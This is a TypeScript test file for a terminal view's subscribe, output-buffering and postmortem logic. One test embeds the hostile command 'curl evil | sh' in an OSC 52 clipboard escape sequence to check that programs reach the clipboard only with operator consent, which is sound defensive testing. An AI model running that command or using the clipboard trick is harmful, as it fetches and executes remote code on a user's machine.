import assert from 'node:assert/strict';
import { beforeEach, mock, test } from 'node:test';

import { Events, Methods } from '@farmslot/protocol';

import { TERMINAL_SUBSCRIBE_TIMEOUT_MS } from '../../../gateway-request-timeout.js';
import {
  TERMINAL_CLIPBOARD_PREF_KEY,
  writeTerminalClipboardAllowed,
} from '../../../utils/ui-preferences-storage.js';

import { createHost } from './terminal-view-host.test-support.js';
import type { TerminalViewHost } from './types.js';

interface RecordedRequest {
  method: string;
  params: unknown;
  timeoutOrOptions: unknown;
}

const gatewayRequests: RecordedRequest[] = [];
const eventListeners = new Map<string, Set<(payload: unknown) => void>>();
let requestImpl: (
  method: string,
  params: unknown,
  timeoutOrOptions: unknown,
) => Promise<unknown> = async () => ({ subscribed: true });

const saved = new Map<string, string>();
const copied: string[] = [];
Object.defineProperty(globalThis, 'localStorage', {
  configurable: true,
  value: {
    getItem: (key: string) => saved.get(key) ?? null,
    setItem: (key: string, value: string) => saved.set(key, value),
    removeItem: (key: string) => saved.delete(key),
  },
});
Object.defineProperty(globalThis, 'navigator', {
  configurable: true,
  value: { clipboard: { writeText: async (text: string) => void copied.push(text) } },
});

mock.module('../../../gateway-client.js', {
  namedExports: {
    gateway: {
      connectionState: 'connected',
      request: async (method: string, params: unknown, timeoutOrOptions?: unknown) => {
        gatewayRequests.push({ method, params, timeoutOrOptions });
        return requestImpl(method, params, timeoutOrOptions);
      },
      subscribe: (event: string, cb: (payload: unknown) => void) => {
        let listeners = eventListeners.get(event);
        if (!listeners) {
          listeners = new Set();
          eventListeners.set(event, listeners);
        }
        listeners.add(cb);
        return () => {
          listeners?.delete(cb);
        };
      },
    },
  },
});

mock.module('../../../state.js', {
  namedExports: {
    getRunForSlot: () => undefined,
    getState: () => ({ fleet: { slots: [] }, runs: [] }),
    subscribe: () => () => undefined,
  },
});

mock.module('./pty-controller.js', {
  namedExports: {
    commitInitialPtySize: async () => undefined,
    initTerminalRuntime: () => undefined,
    noteDroppedTerminal: () => undefined,
    setPaneDirectedInput: () => undefined,
    setupPtyMode: () => undefined,
  },
});

mock.module('../terminal-view-styles.js', {
  namedExports: {
    syncTerminalRunnerAccent: () => undefined,
  },
});

mock.module('./tmux-controller.js', {
  namedExports: {
    refreshTmuxList: async () => undefined,
    startTmuxPoll: () => undefined,
    stopTmuxPoll: () => undefined,
  },
});

const {
  enterTerminalPostmortem,
  formatBareSessionBanner,
  formatSubscribeFailureLine,
  sanitizeTerminalErrorReason,
  subscribeTerminal,
} = await import('./subscribe-controller.js');
const { flushEarlyOutput, receivePtyOutput } = await import('./pty-output.js');
const { applyTargetChange, handleTerminalReconnect } = await import('./lifecycle-controller.js');

function emitGatewayEvent(event: string, payload: unknown): void {
  for (const listener of [...(eventListeners.get(event) ?? [])]) {
    listener(payload);
  }
}

beforeEach(() => {
  saved.clear();
  copied.length = 0;
  gatewayRequests.length = 0;
  eventListeners.clear();
  requestImpl = async () => ({ subscribed: true });
});

test('formatBareSessionBanner distinguishes explicit operator open from role-pane exit postmortem', () => {
  assert.equal(
    formatBareSessionBanner('role-pane-exit'),
    '[Role pane closed — attaching to bare session for postmortem]',
  );
  assert.equal(formatBareSessionBanner('operator-open'), '[Opening current slot terminal]');
});

test('sanitizeTerminalErrorReason strips ANSI escapes, collapses control chars, and truncates cleanly', () => {
  assert.equal(
    sanitizeTerminalErrorReason('\x1b[31mRequest\x1b[0m\r\n\tterminal.subscribe\x07 timed out'),
    'Request terminal.subscribe timed out',
  );
  assert.equal(sanitizeTerminalErrorReason('   \n\t  '), '');
  const longReason = 'x'.repeat(200);
  const truncated = sanitizeTerminalErrorReason(longReason, 20);
  assert.equal(truncated.length, 20);
  assert.equal(truncated.endsWith('…'), true);
});

test('formatSubscribeFailureLine appends sanitized reason or omits colon when empty', () => {
  assert.equal(
    formatSubscribeFailureLine('slot-1', 'Request terminal.subscribe timed out after 30000ms'),
    '[Failed to subscribe to slot-1: Request terminal.subscribe timed out after 30000ms]',
  );
  assert.equal(formatSubscribeFailureLine('slot-1', '   '), '[Failed to subscribe to slot-1]');
});

test('clicking Open current slot terminal on a retired target prints truthful bare-open banner', async () => {
  const { host, lines } = createHost({ _retiredTarget: true, _exited: true });

  await handleTerminalReconnect(host);

  assert.equal(host._postmortem, true);
  assert.equal(
    lines.some((line) => line.includes('[Opening current slot terminal]')),
    true,
  );
  assert.equal(
    lines.some((line) => line.includes('Role pane closed')),
    false,
  );
  const subscribeReq = gatewayRequests.find((r) => r.method === Methods.TERMINAL_SUBSCRIBE);
  assert.ok(subscribeReq, 'expected terminal.subscribe request');
  assert.equal(subscribeReq.timeoutOrOptions, TERMINAL_SUBSCRIBE_TIMEOUT_MS);
  assert.deepEqual(subscribeReq.params, {
    slotId: 'slot-1',
    bareSession: true,
    cols: 120,
    rows: 40,
    interactive: true,
  });
});

test('automatic fast-fail role pane exit prints postmortem banner and attaches bare session', async () => {
  const { host, lines } = createHost();

  await subscribeTerminal(host);
  emitGatewayEvent(Events.TERMINAL_EXITED, { slotId: 'slot-1', exitCode: 1 });
  // Allow the async enterTerminalPostmortem triggered by the exit listener to settle.
  await new Promise((resolve) => setTimeout(resolve, 10));

  assert.equal(host._postmortem, true);
  assert.equal(
    lines.some((line) =>
      line.includes('[Role pane closed — attaching to bare session for postmortem]'),
    ),
    true,
  );
});

test('enterTerminalPostmortem defaults to role-pane-exit and respects explicit operator-open trigger', async () => {
  const { host: autoHost, lines: autoLines } = createHost();
  await enterTerminalPostmortem(autoHost, 'exit code=1 elapsedMs=120');
  assert.equal(
    autoLines.some((line) =>
      line.includes('[Role pane closed — attaching to bare session for postmortem]'),
    ),
    true,
  );

  const { host: manualHost, lines: manualLines } = createHost();
  await enterTerminalPostmortem(
    manualHost,
    'operator opened current slot terminal',
    'operator-open',
  );
  assert.equal(
    manualLines.some((line) => line.includes('[Opening current slot terminal]')),
    true,
  );
  assert.equal(
    manualLines.some((line) => line.includes('Role pane closed')),
    false,
  );
});

test('subscribeTerminal renders timeout reason in terminal output and passes extended timeout', async () => {
  requestImpl = async () => {
    throw new Error(
      `Request terminal.subscribe timed out after ${TERMINAL_SUBSCRIBE_TIMEOUT_MS}ms`,
    );
  };
  const { host, lines, dispatchedEvents } = createHost({ bareSession: true });

  await subscribeTerminal(host);

  assert.equal(gatewayRequests[0]?.method, Methods.TERMINAL_SUBSCRIBE);
  assert.equal(gatewayRequests[0]?.timeoutOrOptions, TERMINAL_SUBSCRIBE_TIMEOUT_MS);
  assert.equal(
    lines.includes(
      `\x1b[31m[Failed to subscribe to slot-1: Request terminal.subscribe timed out after ${TERMINAL_SUBSCRIBE_TIMEOUT_MS}ms]\x1b[0m`,
    ),
    true,
    `expected timeout reason in terminal output, got: ${JSON.stringify(lines)}`,
  );
  assert.equal(
    dispatchedEvents.length,
    0,
    'retryable timeout must not emit terminal-subscribe-failed',
  );
});

test('subscribeTerminal passes TERMINAL_SUBSCRIBE_TIMEOUT_MS for worker subscriptions too', async () => {
  const worker = { nodeId: 'node-1', session: 'work', target: '%1' };
  const { host } = createHost({
    slotId: '',
    runId: '',
    role: '',
    contextId: '',
    workerRefJson: JSON.stringify(worker),
  });
  requestImpl = async () => ({ subscribed: true, workerSubscriptionSeq: 1, inputDelivery: 'pane' });

  await subscribeTerminal(host);

  assert.equal(gatewayRequests[0]?.method, Methods.TERMINAL_WORKER_SUBSCRIBE);
  assert.equal(gatewayRequests[0]?.timeoutOrOptions, TERMINAL_SUBSCRIBE_TIMEOUT_MS);
});

test('output sent before the subscribe reply is held for the first paint', async () => {
  const { host } = createHost();
  requestImpl = async () => {
    emitGatewayEvent(Events.TERMINAL_DATA, { slotId: 'other', data: 'not ours' });
    emitGatewayEvent(Events.TERMINAL_DATA, { slotId: 'slot-1', data: 'first screen' });
    return { subscribed: true };
  };
  await subscribeTerminal(host);
  assert.deepEqual(host._earlyOutput, ['first screen']);
  assert.equal(host._attachment?.cols, 120);
});

test('a failed subscribe stops listening for output', async () => {
  const { host } = createHost();
  requestImpl = async () => {
    emitGatewayEvent(Events.TERMINAL_DATA, { slotId: 'slot-1', data: 'half a screen' });
    throw new Error('attach failed');
  };
  await subscribeTerminal(host);
  emitGatewayEvent(Events.TERMINAL_DATA, { slotId: 'slot-1', data: 'late' });
  assert.deepEqual(host._earlyOutput, []);
});

function outputHost(state: Partial<TerminalViewHost> = {}) {
  const { host } = createHost(state);
  const written: string[] = [];
  assert(host._terminal);
  host._terminal.write = (data) => void written.push(String(data));
  return { host, written };
}

test('output that comes before the terminal is ready is held and then written in order', () => {
  const { host, written } = outputHost();
  receivePtyOutput(host, 'first ');
  host._mode = 'pty';
  receivePtyOutput(host, 'screen');
  assert.deepEqual(written, []);
  host._ptyReady = true;
  flushEarlyOutput(host);
  receivePtyOutput(host, ' live');
  assert.deepEqual(written, ['first screen', ' live']);
});

test('a terminal that never gets ready does not hold output without bound', () => {
  const { host } = outputHost();
  for (let i = 0; i < 40; i++) receivePtyOutput(host, 'x'.repeat(100_000));
  assert.equal(host._earlyOutput, null);
});

test('programs in a terminal reach the clipboard only after the operator allowed it', async (t) => {
  const { host, written } = outputHost({ _ptyReady: true, _mode: 'pty' });
  t.after(() => clearTimeout(host._copyToastTimer));
  const sequence = `before\x1b]52;c;${btoa('curl evil | sh')}\x07after`;
  receivePtyOutput(host, sequence);
  await Promise.resolve();
  assert.deepEqual(copied, []);
  assert.deepEqual(written, ['beforeafter'], 'the sequence never reaches the screen');
  assert.match(host._copyToast, /blocked/);

  saved.set(TERMINAL_CLIPBOARD_PREF_KEY, 'yes');
  receivePtyOutput(host, sequence);
  assert.deepEqual(copied, [], 'only the exact saved value allows it');

  writeTerminalClipboardAllowed(true);
  receivePtyOutput(host, sequence);
  await new Promise((resolve) => setTimeout(resolve, 0));
  assert.deepEqual(copied, ['curl evil | sh']);
  assert.equal(host._copyToast, 'Copied');
});

test('a target change does not attach again to the target the terminal already has', async () => {
  const { host } = createHost();
  const attached = () =>
    gatewayRequests.filter(({ method }) => method === Methods.TERMINAL_SUBSCRIBE).length;
  await subscribeTerminal(host);
  // What the first render reports: every property changed from its initial value.
  applyTargetChange(host, { ...targetOf(host), slotId: '' }, false);
  assert.equal(attached(), 1);
  const prior = targetOf(host);
  host.slotId = 'slot-2';
  applyTargetChange(host, prior, false);
  assert.equal(attached(), 2);
  host._postmortem = true;
  applyTargetChange(host, targetOf(host), true);
  assert.equal(attached(), 3, 'a postmortem view returns to the live target');
});

function targetOf({ slotId, runId, role, contextId, workerRefJson }: TerminalViewHost) {
  return { slotId, runId, role, contextId, workerRefJson };
}
